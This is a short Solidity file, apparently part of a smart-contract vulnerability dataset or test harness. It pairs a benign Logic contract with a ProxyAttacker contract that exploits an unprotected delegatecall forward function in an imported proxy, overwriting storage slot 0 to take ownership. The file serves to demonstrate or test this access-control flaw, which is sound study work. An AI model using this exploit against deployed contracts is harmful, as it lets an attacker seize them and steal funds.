pragma solidity ^0.4.24;

import "../dataset/access_control/proxy.sol";

// Benign logic used by the honest owner through the proxy.
contract Logic {
  address owner;  // slot0 (mirrors Proxy.owner)
  uint256 value;  // slot1
  function setValue(uint256 v) public {
    value = v;
  }
}

// Malicious delegate target + driver. Overwrites Proxy's owner (slot0).
contract ProxyAttacker {
  address owner; // slot0 (mirrors Proxy.owner)

  function attack(address proxy) public {
    bytes memory data = abi.encodeWithSignature("pwn()");
    Proxy(proxy).forward(address(this), data);
  }

  // Executed in the proxy's storage context via delegatecall.
  // msg.sender here is this attacker contract (the caller of forward).
  function pwn() public {
    owner = msg.sender;
  }
}
